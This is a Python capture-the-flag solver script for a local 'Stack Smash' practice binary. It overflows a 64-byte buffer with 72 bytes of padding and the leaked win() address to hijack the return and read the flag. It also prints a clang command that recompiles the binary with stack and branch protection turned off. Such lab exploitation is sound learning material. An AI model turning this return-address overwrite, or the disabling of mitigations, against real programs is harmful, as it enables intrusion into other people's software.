#!/usr/bin/env python3
"""solve_binary2.py — Stack Smash buffer-overflow exploit."""
import subprocess, struct, re, os, sys, time

BINARY = os.path.expanduser("~/Desktop/ctf/c_programs/buffer_overflow")

def main():
    if not os.path.exists(BINARY):
        print(f"[!] Binary not found: {BINARY}")
        sys.exit(1)

    print(f"[*] Spawning {BINARY}")
    p = subprocess.Popen([BINARY],
                         stdin=subprocess.PIPE,
                         stdout=subprocess.PIPE,
                         stderr=subprocess.STDOUT,
                         bufsize=0)

    out = b""
    while b"Enter input:" not in out:
        b = p.stdout.read(1)
        if not b:
            print("[!] Binary exited unexpectedly")
            print("Output so far:", out.decode("latin-1", errors="replace"))
            sys.exit(1)
        out += b

    print("--- Startup output ---")
    print(out.decode("latin-1", errors="replace"))

    m = re.search(rb"win\(\)\s+is at:\s+(0x[0-9a-fA-F]+)", out)
    if not m:
        print("[!] Could not parse win() address")
        p.kill(); sys.exit(1)
    win_addr = int(m.group(1), 16)
    print(f"[+] win() address: {hex(win_addr)}")

    # Payload: 72 bytes padding (64 buf + 8 saved FP) + 8-byte win() address
    payload = b"A" * 72 + struct.pack("<Q", win_addr) + b"\n"
    print(f"[+] Payload ({len(payload)} bytes): {payload!r}")

    p.stdin.write(payload)
    p.stdin.flush()

    time.sleep(0.3)
    resp = p.stdout.read()
    print("--- Response ---")
    print(resp.decode("latin-1", errors="replace"))

    flag_match = re.search(rb"(CTF\{[^}]+\})", resp)
    if flag_match:
        flag = flag_match.group(1).decode()
        print(f"\n[+] FLAG CAPTURED: {flag}")
    else:
        print("\n[!] No flag — likely PAC blocking the return. Recompile fix:")
        print("    clang -mbranch-protection=none -fno-stack-protector -O0 \\")
        print("          -o ~/Desktop/ctf/c_programs/buffer_overflow \\")
        print("          ~/Desktop/ctf/c_programs/buffer_overflow.c")

    p.wait()

if __name__ == "__main__":
    main()
